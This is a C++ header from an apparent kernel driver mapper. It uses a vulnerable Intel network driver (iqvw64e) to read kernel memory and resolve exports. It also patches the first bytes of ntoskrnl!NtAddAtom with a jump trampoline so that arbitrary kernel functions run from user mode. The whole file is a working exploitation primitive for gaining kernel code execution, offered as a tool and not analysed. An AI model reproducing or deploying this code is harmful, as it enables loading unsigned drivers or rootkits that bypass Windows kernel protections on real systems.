#pragma once
// Kernel context: module discovery, export resolution and the call primitive.
//
// export resolution walks the PE export tables of loaded kernel modules by
// reading them through the bridge driver, so imports can be resolved entirely
// from user mode. The call primitive temporarily replaces the first twelve
// bytes of ntoskrnl!NtAddAtom with "mov rax, <target>; jmp rax" and then calls
// ntdll!NtAddAtom, which runs that stub in the System process context. This is
// the standard way to turn a read/write primitive into a call primitive.

#include <cstdint>
#include <cstring>
#include <string>
#include <type_traits>
#include <vector>

#include <windows.h>

#include "log.hpp"
#include "nt_types.hpp"
#include "vuln.hpp"

namespace karto {

class Iqvw64eDriver;

struct KernelModuleInfo {
    std::string name;
    std::uint64_t base = 0;
    std::uint32_t size = 0;
};

class KernelBridge {
public:
    explicit KernelBridge(Iqvw64eDriver& device);

    // Enumerates loaded kernel modules and locates the NtAddAtom stub.
    bool initialize(std::string& error);

    std::uint64_t ntoskrnl_base() const;
    const std::vector<KernelModuleInfo>& modules() const;

    std::uint64_t export_address(std::uint64_t module_base, const char* function_name);
    std::uint64_t export_address_by_ordinal(std::uint64_t module_base, std::uint16_t ordinal);

    // Calls kernel_function_address(rcx=argument_1, ...) in the System context.
    // At most four arguments are supported (the x64 user-mode ABI is reused).
    template <typename T, typename... Arguments>
    bool call(T* result, std::uint64_t kernel_function_address, Arguments... arguments);

private:
    struct ExportDirectoryView {
        std::vector<unsigned char> bytes;
        const IMAGE_EXPORT_DIRECTORY* exports = nullptr;
        std::uint64_t delta = 0;
        std::uint64_t export_rva = 0;
        std::uint64_t export_size = 0;
    };

    bool enumerate_modules();
    bool read_module_headers(std::uint64_t module_base, IMAGE_DOS_HEADER& dos, IMAGE_NT_HEADERS64& nt,
                            IMAGE_DATA_DIRECTORY& export_directory);
    bool load_export_directory(std::uint64_t module_base, ExportDirectoryView& view);
    static bool is_forwarder(const ExportDirectoryView& view, std::uint64_t module_base, std::uint64_t address);

    Iqvw64eDriver& device_;
    std::vector<KernelModuleInfo> modules_;
    std::uint64_t ntoskrnl_ = 0;
    void* user_nt_add_atom_ = nullptr;
    std::uint64_t kernel_nt_add_atom_ = 0;
};

} // namespace karto

// Template definition lives in the header so the call site can specialize the
// result type (NTSTATUS, PVOID, void, ...).
namespace karto {

template <typename T, typename... Arguments>
bool KernelBridge::call(T* result, std::uint64_t kernel_function_address, Arguments... arguments) {
    static_assert(sizeof...(Arguments) <= 4, "the NtAddAtom bridge forwards at most four arguments");

    if (kernel_function_address == 0 || user_nt_add_atom_ == nullptr || kernel_nt_add_atom_ == 0) {
        return false;
    }

    std::uint8_t trampoline[] = {0x48, 0xB8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xFF, 0xE0};
    std::memcpy(&trampoline[2], &kernel_function_address, sizeof(kernel_function_address));

    std::uint8_t original[sizeof(trampoline)];
    if (!device_.read(kernel_nt_add_atom_, original, sizeof(original))) {
        return false;
    }
    if (original[0] == 0x48 && original[1] == 0xB8 && original[10] == 0xFF && original[11] == 0xE0) {
        log_err(L"ntoskrnl!NtAddAtom already contains a call trampoline; another mapper may be running.");
        return false;
    }

    if (!device_.write_readonly(kernel_nt_add_atom_, trampoline, sizeof(trampoline))) {
        return false;
    }

    using KernelFunction = T(__stdcall*)(Arguments...);
    auto kernel_function = reinterpret_cast<KernelFunction>(user_nt_add_atom_);

    if constexpr (std::is_same_v<T, void>) {
        (void)kernel_function(arguments...);
    } else {
        T value = kernel_function(arguments...);
        if (result != nullptr) {
            *result = value;
        }
    }

    const bool restored = device_.write_readonly(kernel_nt_add_atom_, original, sizeof(original));
    if (!restored) {
        log_err(L"Failed to restore ntoskrnl!NtAddAtom; a reboot may be required.");
    }
    return restored;
}

} // namespace karto